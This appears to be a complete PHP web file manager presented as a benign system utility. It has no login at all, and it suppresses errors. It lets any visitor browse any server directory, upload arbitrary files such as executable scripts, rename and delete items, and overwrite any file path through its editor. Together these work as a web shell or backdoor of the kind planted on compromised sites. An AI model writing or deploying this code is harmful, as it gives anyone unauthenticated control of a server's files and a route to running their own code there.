<?php
/**
 * System Utility: WebFileManager v1.2
 * Developed for rapid remote directory maintenance.
 */

@ini_set('display_errors', 0);
@error_reporting(0);
header('Content-Type: text/html; charset=UTF-8');

// Configuration & Directory Resolution
$sys_base = isset($_GET['folder']) ? realpath($_GET['folder']) : false;
$current_folder = ($sys_base && is_dir($sys_base)) ? $sys_base : getcwd();

// Core Helper Functions
function path_concat($base_dir, $target_name) {
    return rtrim($base_dir, '/\\') . DIRECTORY_SEPARATOR . ltrim($target_name, '/\\');
}

function trigger_redirect($destination) {
    header("Location: ?folder=" . urlencode($destination));
    exit();
}

// Handle Incoming POST Submissions
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // 1. File Upload Handler
    if (isset($_FILES['upload_pkg']) && $_FILES['upload_pkg']['error'] === UPLOAD_ERR_OK) {
        $dest_file = path_concat($current_folder, basename($_FILES['upload_pkg']['name']));
        @move_uploaded_file($_FILES['upload_pkg']['tmp_name'], $dest_file);
        trigger_redirect($current_folder);
    }

    // 2. Directory Creation Handler
    if (!empty($_POST['create_folder_name'])) {
        $new_dir_path = path_concat($current_folder, trim($_POST['create_folder_name']));
        if (!file_exists($new_dir_path)) {
            @mkdir($new_dir_path, 0777, true);
        }
        trigger_redirect($current_folder);
    }

    // 3. Rename File / Folder Handler
    if (!empty($_POST['source_item']) && !empty($_POST['destination_item'])) {
        $src_path = path_concat($current_folder, $_POST['source_item']);
        $dst_path = path_concat($current_folder, $_POST['destination_item']);
        @rename($src_path, $dst_path);
        trigger_redirect($current_folder);
    }

    // 4. File Editor Save Handler
    if (isset($_POST['save_target_path'], $_POST['editor_payload']) && $_POST['save_target_path'] !== '') {
        $save_target = $_POST['save_target_path'];
        @file_put_contents($save_target, $_POST['editor_payload']);
        trigger_redirect(dirname($save_target));
    }
}

// Handle GET Deletion Request
if (isset($_GET['remove_item'])) {
    $purge_path = realpath(path_concat($current_folder, $_GET['remove_item']));
    if ($purge_path && strpos($purge_path, $current_folder) === 0) {
        is_dir($purge_path) ? @rmdir($purge_path) : @unlink($purge_path);
    }
    trigger_redirect($current_folder);
}

// Scan Current Directory Contents
$dir_scan = @scandir($current_folder);
$directory_items = is_array($dir_scan) ? array_diff($dir_scan, ['.', '..']) : [];
$upper_directory = dirname($current_folder);
?>
<!DOCTYPE html>
<html>
<head>
    <title>File Manager Pro</title>
    <style>
        body {
            background: #1a1a1a;
            color: #f0f0f0;
            font-family: Helvetica, sans-serif;
            padding: 15px;
        }
        a {
            color: #5ab4ff;
            text-decoration: none;
        }
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 15px;
        }
        th, td {
            border: 1px solid #444;
            padding: 10px;
            text-align: left;
        }
        input, textarea, button {
            background: #2a2a2a;
            color: #fff;
            border: 1px solid #555;
            padding: 6px;
        }
        button {
            cursor: pointer;
        }
    </style>
</head>
<body>

<h2>📁 File Manager Pro</h2>

<p>
    Current Directory: <b><?= htmlspecialchars($current_folder) ?></b>
</p>

<a href="?folder=<?= urlencode($upper_directory) ?>">
    ⬆ Parent Directory
</a>

<hr>

<form method="post" enctype="multipart/form-data">
    <input type="file" name="upload_pkg">
    <button type="submit">Upload File</button>
</form>

<form method="post" style="margin-top:12px;">
    <input name="create_folder_name" placeholder="New Directory Name">
    <button type="submit">Create Directory</button>
</form>

<hr>

<table>
    <thead>
        <tr>
            <th>Item Name</th>
            <th>Available Actions</th>
        </tr>
    </thead>
    <tbody>
        <?php foreach ($directory_items as $entry): ?>
            <?php 
                $absolute_path = path_concat($current_folder, $entry); 
                $is_directory = is_dir($absolute_path);
                $encoded_folder = urlencode($current_folder);
                $encoded_entry = rawurlencode($entry);
                $safe_entry = htmlspecialchars($entry);
            ?>
            <tr>
                <td>
                    <?php if ($is_directory): ?>
                        📂 <a href="?folder=<?= urlencode($absolute_path) ?>"><?= $safe_entry ?></a>
                    <?php else: ?>
                        📄 <?= $safe_entry ?>
                    <?php endif; ?>
                </td>
                <td>
                    <form method="post" style="display:inline">
                        <input type="hidden" name="source_item" value="<?= $safe_entry ?>">
                        <input name="destination_item" size="8" placeholder="Rename">
                        <button type="submit">Rename</button>
                    </form>

                    <a href="?folder=<?= $encoded_folder ?>&remove_item=<?= $encoded_entry ?>" onclick="return confirm('Delete <?= $safe_entry ?>?')">🗑</a> 

                    <?php if (!$is_directory && is_file($absolute_path)): ?>
                        <a href="?folder=<?= $encoded_folder ?>&edit_item=<?= $encoded_entry ?>">✏ Edit</a>
                    <?php endif; ?>
                </td>
            </tr>
        <?php endforeach; ?>
    </tbody>
</table>

<?php
if (!empty($_GET['edit_item'])) {
    $target_edit_file = path_concat($current_folder, $_GET['edit_item']);

    if (is_file($target_edit_file)) {
        $file_content = htmlspecialchars(file_get_contents($target_edit_file));
        $safe_edit_name = htmlspecialchars($_GET['edit_item']);
        $safe_target_path = htmlspecialchars($target_edit_file);
?>

<hr>

<h3>
    Editing File: <?= $safe_edit_name ?>
</h3>

<form method="post">
    <input type="hidden" name="save_target_path" value="<?= $safe_target_path ?>">
    <textarea name="editor_payload" rows="20" cols="100"><?= $file_content ?></textarea>
    <br><br>
    <button type="submit">Save Changes</button>
</form>

<?php
    }
}
?>

</body>
</html>